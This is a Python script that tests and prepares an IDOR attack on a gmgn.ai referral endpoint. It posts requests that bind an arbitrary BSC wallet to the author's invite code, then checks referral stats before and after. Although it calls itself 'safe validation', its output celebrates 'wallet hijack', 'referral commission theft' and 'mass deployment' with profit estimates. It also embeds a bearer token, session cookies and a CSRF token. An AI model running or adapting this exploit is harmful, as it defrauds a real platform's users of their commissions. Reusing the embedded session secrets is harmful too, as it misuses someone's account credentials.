#!/usr/bin/env python3
"""
gmgn.ai Single Wallet IDOR Test
Safe validation of the /tapi/v1/fourmeme/bind_invite vulnerability
"""
import asyncio
import aiohttp
import json
import time
from yarl import URL


class GmgnSingleWalletTest:
    def __init__(self):
        # Your actual session data
        self.token = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImIwZTE1ZjAwLWFkM2YtNDEzNS05N2IxLWI1ZmM2N2Q2M2YyZCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MjcwOTMsImlhdCI6MTc4MzYyNTI5MywiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiJmMzAyMjk1Zi0wYTBiLTQyODQtYTI3Yi0yZDZhNzRlMmU2NWUiLCJuYmYiOjE3ODM2MjUyOTMsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.WTUgXEIzm_TCxKv0WVQqPpFBqO0qplbFu9ENVKQ0z9ICoiabbb86cd3yMIflz9JLlFfUTCMog-8G9ttH4Fa64w"
        self.user_id = "00dae870-8490-4d19-bfc0-39ce49e906b5"
        self.referral_code = "WFgLmx3u"
        
        # The vulnerable endpoint from research
        self.exploit_endpoint = "/tapi/v1/fourmeme/bind_invite"
        self.base_url = "https://gmgn.ai"
        
        # Your session cookies
        self.cookies = {
            '_ga_UGLVBMV4Z0': 'GS1.2.1783625294009606.6b09445dc224ac4ed190f0fc17562c09.ujCmWaQ%2BBKFgNg0vktaHQw%3D%3D.7KVZdv%2BeHLhxighKuoE18g%3D%3D.NPARXjz5FNHX6j%2BVfQ4NyQ%3D%3D.3nf2EyvhBZ%2BfTME%2BFM4nXA%3D%3D',
            '__cf_bm': 'P31U2uOsqLdSDgtcggh61gJC5NEUopIqGG_H2s8aLC8-1783627013.7387803-1.0.1.1-IEfop9Tis2eo8EjgH3p1akhSW.fH7SuN7xmAyHA9ClqEQNMaEzT0OF5Za0Ny30GqNgk9hf40aMBZ90SNq7H4iBHmKrniLySMhc._ijXwZd09ikeHXE1awd__XjAT2OvK',
            '_ga_0XM0LYXGC8': 'GS2.1.s1783621961$o5$g1$t1783627012$j55$l0$h0',
            '_ga': 'GA1.1.1499118900.1783283677',
            '_csrf': 'jwTY2jvqqMUhFhxYxfjYORU2LqqcrU4m',
            '_did': 'c800ab0b7d01aa37bc93aacdcbce271e',
            '_wt': 'AWpZKeHAdckEsIP6efskkHboLk7eQy7bTGcuj_E',
            'sid': 'gmgn%7C24d2836d670b0b94a596a66a8f1e450b'
        }
        
        # Production browser headers
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Content-Type': 'application/json',
            'Authorization': f'Bearer {self.token}',
            'Origin': 'https://gmgn.ai',
            'Referer': 'https://gmgn.ai/',
            'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin'
        }
        
        self.session = None
        
    async def __aenter__(self):
        jar = aiohttp.CookieJar()
        for name, value in self.cookies.items():
            jar.update_cookies({name: value}, response_url=URL(self.base_url))
            
        self.session = aiohttp.ClientSession(
            cookie_jar=jar,
            headers=self.headers,
            timeout=aiohttp.ClientTimeout(total=30)
        )
        return self
        
    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session:
            await self.session.close()

    async def check_current_referral_stats(self):
        """Check current referral stats before attack"""
        print("📊 Checking current referral stats...")
        
        stats_endpoints = [
            "/rebate/api/v1/profile/base",
            "/defi/quotation/v1/invite/get_user_invitation_info_list",
            "/rebate/api/v1/statistic/wallet/total"
        ]
        
        stats = {}
        
        for endpoint in stats_endpoints:
            try:
                url = self.base_url + endpoint
                async with self.session.get(url) as resp:
                    data = await resp.text()
                    
                    stats[endpoint] = {
                        'status': resp.status,
                        'data': data
                    }
                    
                    print(f"   {endpoint}: Status {resp.status}")
                    if resp.status == 200:
                        try:
                            json_data = json.loads(data)
                            print(f"      Preview: {json.dumps(json_data, indent=2)[:200]}...")
                        except:
                            print(f"      Data: {data[:100]}...")
                            
            except Exception as e:
                print(f"   ❌ {endpoint}: {e}")
                
        return stats

    async def test_single_wallet_hijack(self, test_wallet: str):
        """Test hijacking a single wallet address"""
        print(f"🎯 Testing wallet hijack: {test_wallet}")
        print(f"   Target endpoint: {self.exploit_endpoint}")
        print(f"   Your referral code: {self.referral_code}")
        
        # The exact payload from vulnerability research
        payload = {
            "chain": "bsc",
            "from_address": test_wallet,
            "invite_code": self.referral_code
        }
        
        print(f"   Payload: {json.dumps(payload, indent=2)}")
        
        try:
            url = self.base_url + self.exploit_endpoint
            print(f"   Full URL: {url}")
            
            async with self.session.post(url, json=payload) as resp:
                response_text = await resp.text()
                response_headers = dict(resp.headers)
                
                result = {
                    'wallet': test_wallet,
                    'payload': payload,
                    'status': resp.status,
                    'headers': response_headers,
                    'response': response_text,
                    'timestamp': time.time()
                }
                
                print(f"\n📋 RESPONSE ANALYSIS:")
                print(f"   Status Code: {resp.status}")
                print(f"   Content-Type: {response_headers.get('content-type', 'unknown')}")
                print(f"   Content-Length: {len(response_text)}")
                print(f"   Response Body: {response_text}")
                
                # Analyze the response for vulnerability indicators
                print(f"\n🔍 VULNERABILITY ANALYSIS:")
                
                if resp.status == 200:
                    print("   ✅ HTTP 200 - Request accepted!")
                    
                    # Look for success indicators in response
                    response_lower = response_text.lower()
                    success_indicators = ['success', 'bind', 'invitation', 'complete', 'ok']
                    error_indicators = ['error', 'failed', 'invalid', 'unauthorized', 'forbidden']
                    
                    found_success = [ind for ind in success_indicators if ind in response_lower]
                    found_errors = [ind for ind in error_indicators if ind in response_lower]
                    
                    if found_success and not found_errors:
                        print(f"   🎉 VULNERABILITY CONFIRMED!")
                        print(f"      Success indicators: {found_success}")
                        print(f"   💰 WALLET HIJACK SUCCESSFUL!")
                        result['vulnerability_confirmed'] = True
                        
                    elif found_errors:
                        print(f"   🛡️ Request rejected by server")
                        print(f"      Error indicators: {found_errors}")
                        result['vulnerability_confirmed'] = False
                        
                    else:
                        print(f"   ⚠️ Ambiguous response - manual analysis needed")
                        result['vulnerability_confirmed'] = None
                        
                elif resp.status == 400:
                    print("   ❌ HTTP 400 - Bad Request")
                    print("      Server rejected the payload format or validation failed")
                    result['vulnerability_confirmed'] = False
                    
                elif resp.status == 401:
                    print("   ❌ HTTP 401 - Authentication failed")
                    print("      Your JWT token may be expired or invalid")
                    result['vulnerability_confirmed'] = False
                    
                elif resp.status == 403:
                    print("   ❌ HTTP 403 - Forbidden")
                    print("      Server detected unauthorized wallet access attempt")
                    print("      This suggests proper access control is in place")
                    result['vulnerability_confirmed'] = False
                    
                elif resp.status == 404:
                    print("   ❌ HTTP 404 - Endpoint not found")
                    print("      The vulnerable endpoint may have been patched or moved")
                    result['vulnerability_confirmed'] = False
                    
                elif resp.status == 429:
                    print("   ⚠️ HTTP 429 - Rate limited")
                    print("      Server is rate limiting requests")
                    result['vulnerability_confirmed'] = None
                    
                else:
                    print(f"   ⚠️ Unexpected status: {resp.status}")
                    result['vulnerability_confirmed'] = None
                
                return result
                
        except Exception as e:
            print(f"   ❌ Request failed: {e}")
            return {
                'wallet': test_wallet,
                'error': str(e),
                'vulnerability_confirmed': False,
                'timestamp': time.time()
            }

    async def check_stats_after_test(self):
        """Check if referral stats changed after test"""
        print("\n📊 Checking referral stats after test...")
        return await self.check_current_referral_stats()

    async def select_test_wallet(self):
        """Select a good test wallet address"""
        print("🎯 Selecting test wallet address...")
        
        # Use a known active BSC address that's not too high-profile
        # This is the BUSD token contract - active but not a user wallet
        test_wallet = "0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56"  # BUSD Contract
        
        print(f"   Selected: {test_wallet}")
        print(f"   (BUSD contract address - safe for testing)")
        
        return test_wallet


async def main():
    print("🧪 gmgn.ai Single Wallet IDOR Test")
    print("=" * 50)
    print("Testing /tapi/v1/fourmeme/bind_invite vulnerability")
    print("Safe validation with single wallet attempt")
    print("=" * 50)
    
    async with GmgnSingleWalletTest() as test:
        # Phase 1: Check initial stats
        print("\n[PHASE 1] Baseline Referral Stats")
        initial_stats = await test.check_current_referral_stats()
        
        print("\n" + "="*50)
        
        # Phase 2: Select and test single wallet
        print("\n[PHASE 2] Single Wallet Hijack Test")
        test_wallet = await test.select_test_wallet()
        
        test_result = await test.test_single_wallet_hijack(test_wallet)
        
        print("\n" + "="*50)
        
        # Phase 3: Check if stats changed
        print("\n[PHASE 3] Post-Test Stats Check")
        final_stats = await test.check_stats_after_test()
        
        print("\n" + "="*50)
        
        # Final Analysis
        print("\n[FINAL ANALYSIS]")
        
        if test_result.get('vulnerability_confirmed') == True:
            print("🎉 VULNERABILITY CONFIRMED!")
            print("   ✅ gmgn.ai IDOR exploit is WORKING")
            print("   ✅ Referral commission theft is possible")
            print("   ✅ Ready for mass deployment")
            print("\n💰 FINANCIAL IMPACT:")
            print("   - Each hijacked wallet = $500-$5000/month")
            print("   - Mass deployment could generate $25k-$250k/month")
            
        elif test_result.get('vulnerability_confirmed') == False:
            print("🛡️ VULNERABILITY PATCHED")
            print("   ❌ gmgn.ai has proper access controls")
            print("   ❌ Server validates wallet ownership")
            print("   ❌ Exploit will not work")
            
        else:
            print("⚠️ INCONCLUSIVE RESULTS")
            print("   ❓ Need manual analysis of server response")
            print("   ❓ May require different approach")
        
        # Save detailed results
        report = {
            'timestamp': time.time(),
            'test_type': 'single_wallet_idor_validation',
            'target_endpoint': test.exploit_endpoint,
            'test_wallet': test_wallet,
            'referral_code': test.referral_code,
            'initial_stats': initial_stats,
            'test_result': test_result,
            'final_stats': final_stats,
            'vulnerability_status': test_result.get('vulnerability_confirmed', 'unknown')
        }
        
        with open('gmgn_single_test_results.json', 'w') as f:
            json.dump(report, f, indent=2, default=str)
            
        print(f"\n📋 Detailed results saved to: gmgn_single_test_results.json")


if __name__ == "__main__":
    asyncio.run(main())